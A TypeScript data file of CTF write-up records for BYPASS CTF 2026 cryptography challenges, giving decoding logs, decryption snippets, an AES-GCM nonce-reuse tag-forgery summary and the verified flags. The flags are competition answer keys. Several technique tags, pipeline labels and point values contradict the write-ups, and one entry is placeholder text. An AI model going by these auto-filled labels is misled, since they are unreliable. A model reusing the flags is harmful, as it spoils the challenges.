import { ChallengeWriteup } from '../types';

export const CHALLENGES: ChallengeWriteup[] = [
  {
    "id": "cryptography-cordyceps-transmission",
    "slug": "cordyceps-transmission",
    "title": "Cordyceps Transmission",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{4_wh15p3r_5urv1v3d_7h3_5p0r35}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch that never",
    "objective": "Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch that never reached its destination. The communication channel suffered repeated failures, leaving damaged symbols and incomplete records throughout the transmission.",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview `Cordyceps_Transmission.dat` is a two-layer error-correction and cryptographic-chaining container: 1. Outer `SPC9` container: An ASCII/JSON metadata header describing 11 distinct error-correcting / channel-coding records whose concatenated decoded bytes form a hex token. That token derives a key stream (`SHA256` + `HMAC-SHA256` counter mode) used to XOR-decrypt and `zlib`-decompress an embedded 109,567-byte JSON archive. 2.",
    "keySteps": [
      "BYPASS CTF 2026 — Recovered Technical Writeups: > Note: Platform submission/acceptance status is not present in the available conversation history.",
      "Challenge Description: > Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch t",
      "Solution: #### Challenge Overview `Cordyceps_Transmission.dat` is a two-layer error-correction and cryptographic-chaining container: 1. Outer `SPC9` container: An ASCII/JSON metada",
      "C. Missing Information: The following items were not present in the available conversation history and may need to be added manually when consolidating the final team submission: 1. Challenge Ca"
    ],
    "codeSnippet": "[0: Extended Hamming] OK: 9 bytes, max_d=1, dists=[1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1]\n   [1: BCH-like cyclic] OK: 9 bytes, max_d=2, dists=[1, 1, 1, 1, 2, 1, 2, 1, 1, 2, 1]\n   [2: Binary Golay] OK: 9 bytes, max_d=3, dists=[3, 2, 2, 3, 1, 3]\n   [3: Reed Muller] OK: 9 bytes, max_d=7, dists=[5, 6, 5, 4, 5, 7, 4, 2, 1, 1, 6, 2]\n   [4: Unstructured linear] OK: 9 bytes, max_d=3, dists=[2, 2, 3, 3, 2, 2, 1, 1]\n   [5: Convolutional] OK: 18 bytes, cost=7, steps=146\n   [6: F257] n=27, k=14, t=5, required>= 24\n   [6: F257] OK: 14 bytes, errs=5\n   [7: Quaternary majority] OK: 12 bytes, max_diff=2\n   [8: Product parity tiles] OK: 12 bytes, flips=[(1, 1), (0, 0), (1, 2), (2, 3), (2, 0), (3, 3)]\n   [9: Canonical prefix] OK: 12 bytes\n   [10: Punctured parity] OK: 16 bytes\n\n   Recovered 129 bytes total.\n   Token: 1e0c6282174bf2487dbecff6bda7a8f1a667dcb8376a0231f5b236fd5500d26c8d2115560c9c2b897be02f8a93626c09b52f02e4d4509a016f0986cb094be7e315b18e8725264b5c71c5126792f01631e13548243f7528bef97a705bba559331ee3d12adf75360868b11f3887f559a7e409314e6efd0bb97e70f9ecdb95ea95272\n   Decompressed size: 109567 (expected 109567)\n   SHA256: 8ab3dcc5c6620ac22b1a7fd756e170e586fa17bc1f6ab835d7c7678522a2270a\n   Match : True\n   Saved to: /home/gulshan/.gemini/antigravity/brain/300abda6-cd06-4f1e-9e5c-6866f1dad869/scratch/recovered_payload.bin",
    "takeaway": "The following items were not present in the available conversation history and may need to be added manually when consolidating the final team submission: 1.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Cordyceps Transmission"
      }
    ],
    "markdown": "# Cordyceps Transmission\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Challenge Description\n> Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch that never\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Cryptography/cordyceps transmission/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/cordyceps%20transmission)\n- **Key Artifacts:** `Cordyceps_Transmission(1).dat`, `Cordyceps_Transmission.dat`, `ciphertext.bin`, `decrypt_archive.py`, `header.json`\n\n## Challenge Overview & Key Insight\nCordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch that never reached its destination. The communication channel suffered repeated failures, leaving damaged symbols and incomplete records throughout the transmission.\n\n**Recon & Observations:** Analyzed provided Cryptography artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Cordyceps_Transmission.dat` is a two-layer error-correction and cryptographic-chaining container: 1. Outer `SPC9` container: An ASCII/JSON metadata header describing 11 distinct error-correcting / channel-coding records whose concatenated decoded bytes form a hex token. That token derives a key stream (`SHA256` + `HMAC-SHA256` counter mode) used to XOR-decrypt and `zlib`-decompress an embedded 109,567-byte JSON archive. 2.\n\n1. BYPASS CTF 2026 — Recovered Technical Writeups: > Note: Platform submission/acceptance status is not present in the available conversation history.\n2. Challenge Description: > Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch t\n3. Solution: #### Challenge Overview `Cordyceps_Transmission.dat` is a two-layer error-correction and cryptographic-chaining container: 1. Outer `SPC9` container: An ASCII/JSON metada\n4. C. Missing Information: The following items were not present in the available conversation history and may need to be added manually when consolidating the final team submission: 1. Challenge Ca\n\n## Key Commands / Script\n```python\n[0: Extended Hamming] OK: 9 bytes, max_d=1, dists=[1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1]\n   [1: BCH-like cyclic] OK: 9 bytes, max_d=2, dists=[1, 1, 1, 1, 2, 1, 2, 1, 1, 2, 1]\n   [2: Binary Golay] OK: 9 bytes, max_d=3, dists=[3, 2, 2, 3, 1, 3]\n   [3: Reed Muller] OK: 9 bytes, max_d=7, dists=[5, 6, 5, 4, 5, 7, 4, 2, 1, 1, 6, 2]\n   [4: Unstructured linear] OK: 9 bytes, max_d=3, dists=[2, 2, 3, 3, 2, 2, 1, 1]\n   [5: Convolutional] OK: 18 bytes, cost=7, steps=146\n   [6: F257] n=27, k=14, t=5, required>= 24\n   [6: F257] OK: 14 bytes, errs=5\n   [7: Quaternary majority] OK: 12 bytes, max_diff=2\n   [8: Product parity tiles] OK: 12 bytes, flips=[(1, 1), (0, 0), (1, 2), (2, 3), (2, 0), (3, 3)]\n   [9: Canonical prefix] OK: 12 bytes\n   [10: Punctured parity] OK: 16 bytes\n\n   Recovered 129 bytes total.\n   Token: 1e0c6282174bf2487dbecff6bda7a8f1a667dcb8376a0231f5b236fd5500d26c8d2115560c9c2b897be02f8a93626c09b52f02e4d4509a016f0986cb094be7e315b18e8725264b5c71c5126792f01631e13548243f7528bef97a705bba559331ee3d12adf75360868b11f3887f559a7e409314e6efd0bb97e70f9ecdb95ea95272\n   Decompressed size: 109567 (expected 109567)\n   SHA256: 8ab3dcc5c6620ac22b1a7fd756e170e586fa17bc1f6ab835d7c7678522a2270a\n   Match : True\n   Saved to: /home/gulshan/.gemini/antigravity/brain/300abda6-cd06-4f1e-9e5c-6866f1dad869/scratch/recovered_payload.bin\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{4_wh15p3r_5urv1v3d_7h3_5p0r35}\n```\n\n## Takeaway\nThe following items were not present in the available conversation history and may need to be added manually when consolidating the final team submission: 1.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/cordyceps%20transmission",
    "artifactLabel": "artifacts/Cryptography/cordyceps transmission/",
    "artifactFiles": [
      "Cordyceps_Transmission(1).dat",
      "Cordyceps_Transmission.dat",
      "ciphertext.bin",
      "decrypt_archive.py",
      "header.json"
    ]
  },
  {
    "id": "cryptography-ferrite-cathedral",
    "slug": "ferrite-cathedral",
    "title": "Ferrite Cathedral",
    "category": "Cryptography",
    "points": 250,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{ferrite_cathedral_37dce52831380bc71f42511bdab8c12c}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never returned. >",
    "objective": "Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never returned. > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Ferrite_Cathedral.zip` (826.5 KB), containing a single file: `Ferrite_Cathedral.json` (1,490,447 bytes).",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview `Ferrite_Cathedral.json` encodes an initial noisy polynomial-based dispatch recovery problem followed by a 61-entry sequential cryptographic archive. Each archive entry is decrypted by XORing its hex-encoded ciphertext with a `SHAKE256` keystream keyed by the domain string `\"FC\"`, the 1-based big-endian 32-bit sequence number, and the UTF-8 canonical answer from the previous stage, then inflating the result with `zlib`.",
    "keySteps": [
      "Challenge Description: > Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never re",
      "Solution: #### Challenge Overview `Ferrite_Cathedral.json` encodes an initial noisy polynomial-based dispatch recovery problem followed by a 61-entry sequential cryptographic archi",
      "C. Missing Information: - Official platform category label for `Ferrite Cathedral` (the prompt did not include a category header). - Live challenge URL (none was provided; the challenge was supp"
    ],
    "codeSnippet": "import json, hashlib, struct, zlib\n\nwith open(\"Ferrite_Cathedral/Ferrite_Cathedral.json\") as f:\n    DATA = json.load(f)\n\nENTRIES = DATA[\"archive\"][\"entries\"]\nDISPATCH = \"DISPATCH-25D0FD8734BF3B6409507403047B838CF947AA98237AC0F2\"\n\ndef decrypt_entry(seq, prev):\n    ct = bytes.fromhex(ENTRIES[seq - 1])\n    ks = hashlib.shake_256(b\"FC\" + struct.pack(\">I\", seq) + prev.encode(\"utf-8\")).digest(len(ct))\n    pt = bytes(a ^ b for a, b in zip(ct, ks))\n    return json.loads(zlib.decompress(pt).decode(\"utf-8\"))",
    "takeaway": "- Official platform category label for `Ferrite Cathedral` (the prompt did not include a category header). - Live challenge URL (none was provided; the challenge was supplied as a local ZIP archive).",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Ferrite Cathedral"
      }
    ],
    "markdown": "# Ferrite Cathedral\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 250\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Challenge Description\n> Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never returned. >\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Cryptography/ferrite cathedral/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/ferrite%20cathedral)\n- **Key Artifacts:** `Ferrite_Cathedral.json`, `cache.json`, `calibration.json`, `chain_verification.txt`, `decrypt_folio.py`\n\n## Challenge Overview & Key Insight\nFerrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never returned. > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Ferrite_Cathedral.zip` (826.5 KB), containing a single file: `Ferrite_Cathedral.json` (1,490,447 bytes).\n\n**Recon & Observations:** Analyzed provided Cryptography artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Ferrite_Cathedral.json` encodes an initial noisy polynomial-based dispatch recovery problem followed by a 61-entry sequential cryptographic archive. Each archive entry is decrypted by XORing its hex-encoded ciphertext with a `SHAKE256` keystream keyed by the domain string `\"FC\"`, the 1-based big-endian 32-bit sequence number, and the UTF-8 canonical answer from the previous stage, then inflating the result with `zlib`.\n\n1. Challenge Description: > Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never re\n2. Solution: #### Challenge Overview `Ferrite_Cathedral.json` encodes an initial noisy polynomial-based dispatch recovery problem followed by a 61-entry sequential cryptographic archi\n3. C. Missing Information: - Official platform category label for `Ferrite Cathedral` (the prompt did not include a category header). - Live challenge URL (none was provided; the challenge was supp\n\n## Key Commands / Script\n```python\nimport json, hashlib, struct, zlib\n\nwith open(\"Ferrite_Cathedral/Ferrite_Cathedral.json\") as f:\n    DATA = json.load(f)\n\nENTRIES = DATA[\"archive\"][\"entries\"]\nDISPATCH = \"DISPATCH-25D0FD8734BF3B6409507403047B838CF947AA98237AC0F2\"\n\ndef decrypt_entry(seq, prev):\n    ct = bytes.fromhex(ENTRIES[seq - 1])\n    ks = hashlib.shake_256(b\"FC\" + struct.pack(\">I\", seq) + prev.encode(\"utf-8\")).digest(len(ct))\n    pt = bytes(a ^ b for a, b in zip(ct, ks))\n    return json.loads(zlib.decompress(pt).decode(\"utf-8\"))\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{ferrite_cathedral_37dce52831380bc71f42511bdab8c12c}\n```\n\n## Takeaway\n- Official platform category label for `Ferrite Cathedral` (the prompt did not include a category header). - Live challenge URL (none was provided; the challenge was supplied as a local ZIP archive).\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/ferrite%20cathedral",
    "artifactLabel": "artifacts/Cryptography/ferrite cathedral/",
    "artifactFiles": [
      "Ferrite_Cathedral.json",
      "cache.json",
      "calibration.json",
      "chain_verification.txt",
      "decrypt_folio.py"
    ]
  },
  {
    "id": "cryptography-firefly-archive",
    "slug": "firefly-archive",
    "title": "Firefly Archive",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{second_order_descent_7497eb5d25611640406119fd7a02f154}",
    "techniques": [
      "RSA",
      "GF(2) / Linear Algebra",
      "ELF / Binary RE"
    ],
    "summary": "Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordyceps mutat",
    "objective": "Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordyceps mutation. Something changed between the recordings. Hidden within their disagreement lies the last surviving secret.",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview The challenge publishes two moment archives (`vellum` and `glass`) derived from a Galois-invariant configuration of 21 2-jets over $K = \\mathbb{F}_p[i]$, where $p = 2^{31} - 1 = 2147483647$. Both archives share the same underlying 21 intersection points and first-order slopes, but differ in their second-order curvatures (`curve_a` vs. `curve_b`).",
    "keySteps": [
      "Challenge Description: > Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordy",
      "Solution: #### Challenge Overview The challenge publishes two moment archives (`vellum` and `glass`) derived from a Galois-invariant configuration of 21 2-jets over $K = \\mathbb{F}",
      "Transpose to find pivot rows among row_mons: Ht = [[H[i][j] for i in range(len(row_mons))] for j in piv_cols] rank2, piv_rows = mat_rank_and_pivots_mod_p(Ht) assert rank2 == rank",
      "Basis monomials for columns and rows: C = [col_mons[j] for j in piv_cols] R = [row_mons[i] for i in piv_rows] assert max(a + b for a, b in R) + max(a + b for a, b in C) + 1 <= DEGREE H_RC =...",
      "Polynomial arithmetic over F_p: def poly_trim(f): while f and f[-1] == 0: f.pop() return f def poly_add(a, b): n = max(len(a), len(b)) res = [( (a[i] if i < len(a) else 0) + (b[i] if i < len(b)..."
    ],
    "codeSnippet": "import itertools\nimport hashlib\nimport hmac\nimport json\nimport random\nfrom pathlib import Path\nfrom jet_spec import K, P, key_for\nfrom challenge import cross, normalize, line_through, intersect, transform_jet, transform_quadratic_jet\n\nZERO, ONE = K(0), K(1)\n\ndef json_to_jet(arr):\n    return tuple(K(a, b) for a, b in arr)\n\ndef inv3(M):\n    \"\"\"Inverse of a 3x3 matrix over K.\"\"\"\n    a, b, c = M[0]\n    d, e, f = M[1]\n    g, h, i = M[2]\n    det = a*(e*i - f*h) - b*(d*i - f*g) + c*(d*h - e*g)\n    if not det:\n        raise ValueError(\"Singular 3x3\")\n    inv_d = det.inverse()\n    return [\n        [(e*i - f*h)*inv_d, (c*h - b*i)*inv_d, (b*f - c*e)*inv_d],\n        [(f*g - d*i)*inv_d, (a*i - c*g)*inv_d, (c*d - a*f)*inv_d],\n        [(d*h - e*g)*inv_d, (b*g - a*h)*inv_d, (a*e - b*d)*inv_d],\n    ]\n\ndef mat3_mul(A, B):\n    return [[sum((A[i][k]*B[k][j] for k in range(3)), ZERO) for j in range(3)] for i in range(3)]\n\ndef mat3_vec(A, v):\n    return tuple(sum((A[i][k]*v[k] for k in range(3)), ZERO) for i in range(3))\n\ndef k_nullspace(A):\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the request prompt but not attached to this conversation. Formatting was applied directly from the structure specified in Section 3. 2.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Firefly Archive"
      }
    ],
    "markdown": "# Firefly Archive\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** RSA, GF(2) / Linear Algebra, ELF / Binary RE\n\n## Challenge Description\n> Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordyceps mutat\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Cryptography/firefly archive/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/firefly%20archive)\n- **Key Artifacts:** `challenge.py`, `cremona_recovery.log`, `extract_jets.py`, `firefly-archive.zip`, `firefly-original-solvers.zip`\n\n## Challenge Overview & Key Insight\nFirefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordyceps mutation. Something changed between the recordings. Hidden within their disagreement lies the last surviving secret.\n\n**Recon & Observations:** Analyzed provided Cryptography artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The challenge publishes two moment archives (`vellum` and `glass`) derived from a Galois-invariant configuration of 21 2-jets over $K = \\mathbb{F}_p[i]$, where $p = 2^{31} - 1 = 2147483647$. Both archives share the same underlying 21 intersection points and first-order slopes, but differ in their second-order curvatures (`curve_a` vs. `curve_b`).\n\n1. Challenge Description: > Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordy\n2. Solution: #### Challenge Overview The challenge publishes two moment archives (`vellum` and `glass`) derived from a Galois-invariant configuration of 21 2-jets over $K = \\mathbb{F}\n3. Transpose to find pivot rows among row_mons: Ht = [[H[i][j] for i in range(len(row_mons))] for j in piv_cols] rank2, piv_rows = mat_rank_and_pivots_mod_p(Ht) assert rank2 == rank\n4. Basis monomials for columns and rows: C = [col_mons[j] for j in piv_cols] R = [row_mons[i] for i in piv_rows] assert max(a + b for a, b in R) + max(a + b for a, b in C) + 1 <= DEGREE H_RC =...\n5. Polynomial arithmetic over F_p: def poly_trim(f): while f and f[-1] == 0: f.pop() return f def poly_add(a, b): n = max(len(a), len(b)) res = [( (a[i] if i < len(a) else 0) + (b[i] if i < len(b)...\n\n## Key Commands / Script\n```python\nimport itertools\nimport hashlib\nimport hmac\nimport json\nimport random\nfrom pathlib import Path\nfrom jet_spec import K, P, key_for\nfrom challenge import cross, normalize, line_through, intersect, transform_jet, transform_quadratic_jet\n\nZERO, ONE = K(0), K(1)\n\ndef json_to_jet(arr):\n    return tuple(K(a, b) for a, b in arr)\n\ndef inv3(M):\n    \"\"\"Inverse of a 3x3 matrix over K.\"\"\"\n    a, b, c = M[0]\n    d, e, f = M[1]\n    g, h, i = M[2]\n    det = a*(e*i - f*h) - b*(d*i - f*g) + c*(d*h - e*g)\n    if not det:\n        raise ValueError(\"Singular 3x3\")\n    inv_d = det.inverse()\n    return [\n        [(e*i - f*h)*inv_d, (c*h - b*i)*inv_d, (b*f - c*e)*inv_d],\n        [(f*g - d*i)*inv_d, (a*i - c*g)*inv_d, (c*d - a*f)*inv_d],\n        [(d*h - e*g)*inv_d, (b*g - a*h)*inv_d, (a*e - b*d)*inv_d],\n    ]\n\ndef mat3_mul(A, B):\n    return [[sum((A[i][k]*B[k][j] for k in range(3)), ZERO) for j in range(3)] for i in range(3)]\n\ndef mat3_vec(A, v):\n    return tuple(sum((A[i][k]*v[k] for k in range(3)), ZERO) for i in range(3))\n\ndef k_nullspace(A):\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{second_order_descent_7497eb5d25611640406119fd7a02f154}\n```\n\n## Takeaway\n1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the request prompt but not attached to this conversation. Formatting was applied directly from the structure specified in Section 3. 2.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/firefly%20archive",
    "artifactLabel": "artifacts/Cryptography/firefly archive/",
    "artifactFiles": [
      "challenge.py",
      "cremona_recovery.log",
      "extract_jets.py",
      "firefly-archive.zip",
      "firefly-original-solvers.zip"
    ]
  },
  {
    "id": "cryptography-forbidden-signal",
    "slug": "forbidden-signal",
    "title": "Forbidden Signal",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{053407e2800721e405e47803e978b8a6}",
    "techniques": [
      "AES-GCM"
    ],
    "summary": "Approach-First Cryptanalysis: AES-GCM Nonce-Reuse Forbidden Attack over GF(2^128), GHASH Key Recovery & Authentication Tag Forgery",
    "objective": "Forbidden Signal demonstrates the classic AES-GCM Forbidden Attack (Joux, 2006) caused by reusing a 12-byte nonce across multiple authenticated encryptions. The artifact D:\\Downloads\\transmissions.json (432 bytes) provides two 16-byte ciphertext/tag pairs ((ct1, tag1), (ct2, tag2)) encrypted under the same 12-byte nonce with empty AAD, alongside a third target transmission (target_aad = 'checkpoint-clear-signal',...",
    "triage": "Read-only triage of D:\\Downloads\\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812). Per the challenge specification, the flag is directly BYPASS_CTF{<forged tag, lowercase hex, no spaces>}}—requiring no remote decryption server, since AES-GCM nonce reuse compromises authentication (GHASH key H and E_K(J0)) completely offline.",
    "approach": "Both recovered parameters were verified algebraically against the original pairs: recomputing tag1 and tag2 from H = e2032769e3f7a4366054554d6d02e010 and E_K(J0) = 16c50c5ddd77686e7710f2d7c3f07bf1 matches transmissions.json byte-for-byte. Evaluating GHASH over target_aad ('checkpoint-clear-signal') and target_ct (48 bytes) yields 053407e2800721e405e47803e978b8a6, confirming BYPASS_CTF{053407e2800721e405e47803e978b8a6}.",
    "keySteps": [
      "Executive Summary: Forbidden Signal demonstrates the classic AES-GCM Forbidden Attack (Joux, 2006) caused by reusing a 12-byte nonce across multiple authenticated encryptions. The artifact D:\\Downloa",
      "Triage & Format Clarification: Read-only triage of D:\\Downloads\\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812).",
      "Verification Notes: Both recovered parameters were verified algebraically against the original pairs: recomputing tag1 and tag2 from H = e2032769e3f7a4366054554d6d02e010 and E_K(J0) = 16c50c5ddd77686e",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): AES-GCM Nonce Reuse, GF(2^128) Key Recovery & Tag Forgery.",
      "Lessons Learned & Hardening: Enforce Unique Nonces: Never reuse a nonce/IV under the same AES-GCM key; a single collision exposes both the GHASH authentication key H and the counter-0 mask E_K(J0),..."
    ],
    "codeSnippet": "",
    "takeaway": "Enforce Unique Nonces: Never reuse a nonce/IV under the same AES-GCM key; a single collision exposes both the GHASH authentication key H and the counter-0 mask E_K(J0), enabling arbitrary tag forgery.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "AES-GCM",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Forbidden Signal"
      }
    ],
    "markdown": "# Forbidden Signal\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** AES-GCM\n\n## Challenge Description\n> Approach-First Cryptanalysis: AES-GCM Nonce-Reuse Forbidden Attack over GF(2^128), GHASH Key Recovery & Authentication Tag Forgery\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nForbidden Signal demonstrates the classic AES-GCM Forbidden Attack (Joux, 2006) caused by reusing a 12-byte nonce across multiple authenticated encryptions. The artifact D:\\Downloads\\transmissions.json (432 bytes) provides two 16-byte ciphertext/tag pairs ((ct1, tag1), (ct2, tag2)) encrypted under the same 12-byte nonce with empty AAD, alongside a third target transmission (target_aad = 'checkpoint-clear-signal',...\n\n**Recon & Observations:** Read-only triage of D:\\Downloads\\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812). Per the challenge specification, the flag is directly BYPASS_CTF{<forged tag, lowercase hex, no spaces>}}—requiring no remote decryption server, since AES-GCM nonce reuse compromises authentication (GHASH key H and E_K(J0)) completely offline.\n\n## Step-by-Step Approach / Exploit / Math\nBoth recovered parameters were verified algebraically against the original pairs: recomputing tag1 and tag2 from H = e2032769e3f7a4366054554d6d02e010 and E_K(J0) = 16c50c5ddd77686e7710f2d7c3f07bf1 matches transmissions.json byte-for-byte. Evaluating GHASH over target_aad ('checkpoint-clear-signal') and target_ct (48 bytes) yields 053407e2800721e405e47803e978b8a6, confirming BYPASS_CTF{053407e2800721e405e47803e978b8a6}.\n\n1. Executive Summary: Forbidden Signal demonstrates the classic AES-GCM Forbidden Attack (Joux, 2006) caused by reusing a 12-byte nonce across multiple authenticated encryptions. The artifact D:\\Downloa\n2. Triage & Format Clarification: Read-only triage of D:\\Downloads\\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812).\n3. Verification Notes: Both recovered parameters were verified algebraically against the original pairs: recomputing tag1 and tag2 from H = e2032769e3f7a4366054554d6d02e010 and E_K(J0) = 16c50c5ddd77686e\n4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): AES-GCM Nonce Reuse, GF(2^128) Key Recovery & Tag Forgery.\n5. Lessons Learned & Hardening: Enforce Unique Nonces: Never reuse a nonce/IV under the same AES-GCM key; a single collision exposes both the GHASH authentication key H and the counter-0 mask E_K(J0),...\n\n## Verified Flag\n```text\nBYPASS_CTF{053407e2800721e405e47803e978b8a6}\n```\n\n## Takeaway\nEnforce Unique Nonces: Never reuse a nonce/IV under the same AES-GCM key; a single collision exposes both the GHASH authentication key H and the counter-0 mask E_K(J0), enabling arbitrary tag forgery.\n"
  },
  {
    "id": "cryptography-half-a-key",
    "slug": "half-a-key",
    "title": "Half a Key",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{c0ppersm1th_sees_th3_h4lf_y0u_h1d}",
    "techniques": [
      "AES-GCM",
      "Lattice / LLL",
      "Coppersmith",
      "RSA"
    ],
    "summary": "Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not i",
    "objective": "Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.",
    "triage": "Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.",
    "approach": "Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.",
    "keySteps": [
      "BYPASS CTF 2026 — Recovered Technical Writeups: Online Round Recovery scope: this conversation and its accompanying transcript",
